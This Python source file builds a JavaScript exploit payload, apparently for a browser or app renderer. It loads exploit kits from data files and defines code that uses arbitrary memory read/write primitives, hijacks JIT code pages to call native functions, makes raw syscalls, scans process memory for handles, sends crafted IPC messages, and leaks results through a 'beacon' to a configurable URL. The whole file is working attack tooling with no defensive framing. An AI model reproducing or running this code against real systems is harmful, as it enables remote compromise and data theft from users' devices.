import json
import os as _os
import re
from build_leak_msg import build_beacon_template

_DATA_DIR = _os.path.join(_os.path.dirname(_os.path.abspath(__file__)), 'data')

def build_js(extra_js, beacon_base_url='http://127.0.0.1'):
    pre = open(_os.path.join(_DATA_DIR, 'js_prelude.js')).read()
    kit = open(_os.path.join(_DATA_DIR, 'js_kit.js')).read()
    ckitjs = open(_os.path.join(_DATA_DIR, 'ckit_v5_kit.js')).read()
    SIGW = [int(x.strip()) for x in re.search(r'var sigWords = \[([^\]]+)\];', pre).group(1).split(',')]
    B_HEX, B_DATA_OFF, B_BASE_OFF, B_LEN = build_beacon_template(beacon_base_url)

    common = r'''
  var SIGW = __SIGW__;
  var B_HEX = '__B_HEX__';
  var B_DATA_OFF = __B_DATA_OFF__;
  var ebCS = 0, fnQHS = 0;
  var B_ADDR = (CMEM + __B_BASE_OFF__)>>>0;

  function hexToU8(hexStr) {
    var nb = hexStr.length >>> 1, u8 = new Uint8Array(nb);
    for (var j = 0; j < nb; j++) {
      var hi = hexStr.charCodeAt(2*j), lo = hexStr.charCodeAt(2*j+1);
      u8[j] = (hi<=57?hi-48:hi-87)*16 + (lo<=57?lo-48:lo-87);
    }
    return u8;
  }
  function copyC(dst, u8) {
    var S = mustAddrof(u8) & ~1;
    var src = ((r32((S+28)>>>0)>>>0) + (r32((S+32)>>>0)>>>0))>>>0;
    cCall('memcpy', dst>>>0, src>>>0, u8.length>>>0, 0, 0);
    return r32(dst)>>>0;
  }
  function satOf(h) {
    eval('');
    if (!h) return 0xffffffff;
    return (cCall('cm_qhs_packed2', h>>>0, fnQHS>>>0, 0,0)|0) & 0xffff;
  }
  function sendRawMsg(hULF, mAddr, mLen) {
    eval('');
    var oA = (CMEM + 0x502000)>>>0, oB = (CMEM + 0x502100)>>>0;
    cCall('cm_create_mp', oA>>>0, 0,0,0); cCall('cm_create_mp', oB>>>0, 0,0,0);
    var hA0 = r32(oA)>>>0, hA1 = r32((oA+4)>>>0)>>>0, hB0 = r32(oB)>>>0, hB1 = r32((oB+4)>>>0)>>>0;
    var hAddr = (CMEM + 0x500000)>>>0, args = (CMEM + 0x501000)>>>0;
    for (var i = 0; i < 16; i++) w32((hAddr+i*4)>>>0, 0);
    w32(hAddr, hA0); w32((hAddr+4)>>>0, hB0);
    w32(args, hULF>>>0); w32(args+4, mAddr>>>0); w32(args+8, mLen>>>0); w32(args+12, hAddr); w32(args+16, 2);
    var ok = cCall('cm_send_with_handles', args>>>0, 0,0,0,0);
    var i0 = r32((hAddr + 256)>>>0)>>>0, i1 = r32((hAddr + 260)>>>0)|0;
    window.__keep.push(hA1); window.__keep.push(hB1);
    return {ok: ok, hA1: hA1, hB1: hB1, i0: i0, i1: i1};
  }
  function rawRep(tag, txt) {
    eval('');
    try {
      var s = String(tag) + ':' + String(txt);
      if (s.length > 60) s = s.substring(0, 60);
      var dst = (B_ADDR + B_DATA_OFF)>>>0;
      for (var w = 0; w < 30; w++) {
        var k = 2 * w;
        var c0 = k < s.length ? (s.charCodeAt(k) & 0xff) : 0;
        var c1 = (k+1) < s.length ? (s.charCodeAt(k+1) & 0xff) : 0;
        var a0 = ((c0 >>> 4) < 10) ? (48 + (c0 >>> 4)) : (87 + (c0 >>> 4));
        var a1 = ((c0 & 15) < 10) ? (48 + (c0 & 15)) : (87 + (c0 & 15));
        var a2 = ((c1 >>> 4) < 10) ? (48 + (c1 >>> 4)) : (87 + (c1 >>> 4));
        var a3 = ((c1 & 15) < 10) ? (48 + (c1 & 15)) : (87 + (c1 & 15));
        var word = (a0 | (a1 << 8) | (a2 << 16) | (a3 << 24)) >>> 0;
        w32((dst + w*4)>>>0, word);
      }
      sendRawMsg(window.__bUlf>>>0, B_ADDR, __B_LEN__);
    } catch(e) {}
  }
  function readUC(hUC) {
    eval('');
    var out = [], qs = satOf(hUC), g = 0;
    while ((qs & 1) && g++ < 6) {
      var outB = (CMEM + 0x630000)>>>0, infoB = (CMEM + 0x640000)>>>0;
      if (cCall('cm_read_msg_ext', hUC>>>0, outB>>>0, 8192, infoB>>>0, 0) !== 1) break;
      var b = r32(infoB)>>>0;
      var ord = b>=16?r32(outB+12):-1;
      var ec = b>=76?(r32(outB+72)|0):0;
      out.push(ord + '/' + ec);
      var nh2 = r32(infoB + 6*4)>>>0;
      for (var j = 0; j < nh2 && j < 16; j++) { var hh = r32((infoB+(16+j)*4)>>>0)>>>0; if (hh) cCall('cm_close_handle', hh>>>0,0,0,0); }
      qs = satOf(hUC);
    }
    return out.join(',') + '|s' + (qs & 0xffff);
  }

  // Force interpreter on JIT-sensitive code-cave helpers so w32 stores to jt are never reordered/eliminated by TurboFan
  writeJtWords = function(ws) {
    eval('');
    for (var i = 0; i < ws.length; i++) w32((jt + i*4) >>> 0, ws[i]);
  };
  callArm = function(fn, a0, a1, a2, a3, a4, a5, a6, a7) {
    eval('');
    writeJtWords(callWords);
    w32((jt + CALL_LIT_IDX*4) >>> 0, outB);
    w32(outB, fn >>> 0);
    w32((outB+4) >>> 0, (a0||0) >>> 0);
    w32((outB+8) >>> 0, (a1||0) >>> 0);
    w32((outB+12) >>> 0, (a2||0) >>> 0);
    w32((outB+16) >>> 0, (a3||0) >>> 0);
    w32((outB+20) >>> 0, (a4||0) >>> 0);
    w32((outB+24) >>> 0, (a5||0) >>> 0);
    w32((outB+28) >>> 0, (a6||0) >>> 0);
    w32((outB+32) >>> 0, (a7||0) >>> 0);
    var rv = wmain();
    writeJtWords(sysWords);
    return rv | 0;
  };
  cCall = function(name, a0, a1, a2, a3, a4, a5) {
    eval('');
    return callArm(CKIT_BASE + CKIT_SYMS[name], a0||0, a1||0, a2||0, a3||0, a4||0, a5||0);
  };

  // Common init with proven separated steps, then call userTest() global
  installKit(); loadCKit(CMEM);
  cCall('ckit_init', window.__pipeWr, window.__pipeRd, 0, 0);
  var SARM = (CMEM + 0x780000)>>>0, SIGM = (CMEM + 0x780200)>>>0, SACT = (CMEM + 0x780300)>>>0;
  for (var si = 0; si < SIGW.length; si++) w32((SARM + si*4)>>>0, SIGW[si]>>>0);
  w32((SARM + 72)>>>0, SIGM>>>0);
  w32(SACT>>>0, SARM>>>0); w32((SACT+4)>>>0, 0x04000004>>>0); w32((SACT+8)>>>0, (SARM + 64)>>>0);
  w32((SACT+12)>>>0, 0); w32((SACT+16)>>>0, 0);
  sysCall(174, 31, SACT, 0, 8, 0, 0);
  report('sg-reloc', 'sgrc=ok');

  setTimeout(function() {
    try {
      if (cCall('ckit_test', 0,0,0,0) !== 42) { report('FATAL-ckit-test', 'bad'); return; }
      ebCS = cCall('cm_find_ebcs', 0xa0000000, 0xc0000000, 0,0,0) >>> 0;
      if (!ebCS || (ebCS & 0xfff) !== 0 || ebCS < 0x10000000) { report('FATAL-ebcs', 'ebCS=' + ebCS); return; }
      cCall('ckit_init', window.__pipeWr, window.__pipeRd, ebCS, 0);
      cCall('cm_set_thunks', (ebCS + 0x3915028)>>>0, 0,0,0);
      fnQHS = cCall('cm_read_thunk_word', (ebCS + 0x3915028)>>>0, 4, 0,0) >>> 0;
      report('thunks', 'ebCS=0x' + ebCS.toString(16));

      setTimeout(function() {
        try {
          window.__keep = [];
          window.__ulfList = [];
          var vt = (ebCS + 0x3772878)>>>0;
          var wantPtr = (CMEM + 0x600000)>>>0, cntPtr = (CMEM + 0x600100)>>>0, outBase = (CMEM + 0x601000)>>>0, sargs = (CMEM + 0x610000)>>>0;
          for (var z = 0; z < 64; z++) w32((outBase+z*4)>>>0, 0);
          w32(cntPtr, 0); w32(wantPtr, (ebCS + 3761917)>>>0);
          w32(sargs+0, 0x90000000); w32(sargs+4, 0xd0000000); w32(sargs+8, vt>>>0); w32(sargs+12, fnQHS>>>0);
          w32(sargs+16, 1); w32(sargs+20, wantPtr>>>0); w32(sargs+24, cntPtr>>>0); w32(sargs+28, outBase>>>0);
          cCall('cm_fs_scan_live', sargs>>>0, 0,0,0,0);
          var n = r32(cntPtr)>>>0;
          for (var k = 0; k < n; k++) { var hh = r32((outBase+k*4)>>>0)>>>0; if (satOf(hh) === 0x12) window.__ulfList.push(hh); }
          if (window.__ulfList.length < 2) { report('FATAL-ulfs', 'n=' + window.__ulfList.length); return; }
          window.__bUlf = window.__ulfList[__BULF_IDX__]>>>0;
          copyC(B_ADDR, hexToU8(B_HEX));
          rawRep('init-check', 'bUlf=' + window.__bUlf);
          report('PRELUDE_OK', 'ulfs=' + window.__ulfList.length);
          setTimeout(function() { try { userTest(); } catch(eu) { rawRep('EXC-userTest', String(eu)); } }, 150);
        } catch(e3) { report('FATAL-s3', String(e3)); }
      }, 150);
    } catch(e2) { report('FATAL-s2', String(e2)); }
  }, 120);
'''
    common = common.replace('__SIGW__', json.dumps(SIGW)).replace('__B_HEX__', B_HEX).replace('__B_DATA_OFF__', str(B_DATA_OFF)).replace('__B_BASE_OFF__', str(B_BASE_OFF)).replace('__B_LEN__', str(B_LEN))
    js = pre + '\n' + kit + '\n' + ckitjs + '\n' + common + '\n' + extra_js + '\n})();\n'
    try:
        import esprima
    except ImportError:
        esprima = None
    if esprima is not None:
        esprima.parseScript(js)
    return js
